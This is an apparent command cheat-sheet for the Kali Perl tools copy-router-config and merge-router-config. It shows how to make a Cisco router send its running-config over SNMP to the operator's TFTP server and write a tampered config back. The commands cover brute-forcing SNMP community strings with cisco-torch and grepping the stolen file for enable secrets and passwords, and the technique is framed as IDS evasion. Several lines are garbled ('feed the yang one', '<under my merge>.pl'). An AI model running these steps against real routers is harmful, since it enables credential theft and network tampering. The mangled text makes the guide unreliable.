# Introduction
+ copy-router-config.pl (+ merge-router-config.pl) copies or merges a Cisco router running-config over TFTP, invoking it through SNMP.
+ It flips the enable SNMP->TFTP write sequence: sets `tftp-server`, forces `write network`, then fetches the config file.
+ Only needs one thing: a valid read-write SNMP community string — no router console, no Telnet password.
+ merge-router-config is the same flow with two configs, letting you graft a routed config into a fresh copy for tampering.

# Commands
1. **Copy a router config to your TFTP server (arguments order = router, community, [tftp server]):**
```bash
$ copy-router-config.pl 192.168.0.10 public 192.168.0.99
```
+ Router writes `running-config` to `192.168.0.99`, then the script pulls it locally.

2. **Merge two configs to craft a tampered copy:**
```bash
$ merge-router-config.pl 192.168.0.10 192.168.0.99 public
```
+ Fetches the config, then writes a *merged* version back — real-world config-injection demo.

3. **Grab the community string from a Huawei/cisco-torch sweep first:**
```bash
$ cisco-torch -s 192.168.0.0/24
```
+ Torch brute-forces the SNMP community; feed the yang one into copy-router-config.

4. **Start the TFTP server manually if it isn't already running:**
```bash
$ sudo systemctl start tftpd-hpa
```
+ The scripts assume a TFTP service is listening on 69/udp on the machine you name.

5. **Inspect the retrieved config locally once downloaded:**
```bash
$ grep -E "enable|snmp|password" router-running-config.txt
```
+ Enable secrets, SNMP strings and ACLs are what you were after.

## Options
+ Script usage: `copy-router-config.pl <router-ip> <snmp-community> [tftp-ip]` (tftp-ip defaults to your own IP).
+ <under my merge>.pl reading order differs: `merge-router-config.pl <router-ip> <tftp-ip> <community>` — check the pod comments.
+ No threading/flags — runs synchronously, blocks until TFTP fetch completes or times out.
+ OIDs touched: `.1.3.6.1.4.1.9.2.1.55` (write) and `...9.2.1.53` family under the old Cisco MIB.

## Notes
+ Install on Kali: `apt install copy-router-config` (both .pl scripts ship in the same package).
+ Arch: no package — it's a tiny Perl script from the Kali GitLab; copy it by hand, plus `pacman -S perl net-snmp tftp-hpa`.
+ Needs an RW (write-enabled) community, not just RO — `public` usually won't cut it for the merge/save step.
+ Old-SNMP only: Cisco devices with SNMPv3 or strict ACLs refuse this entirely — silent IDS-evasion era technique.
+ Safer lab equivalent: `snmpset` against the same OIDs, or IOS command `copy running-config tftp://` interactively.
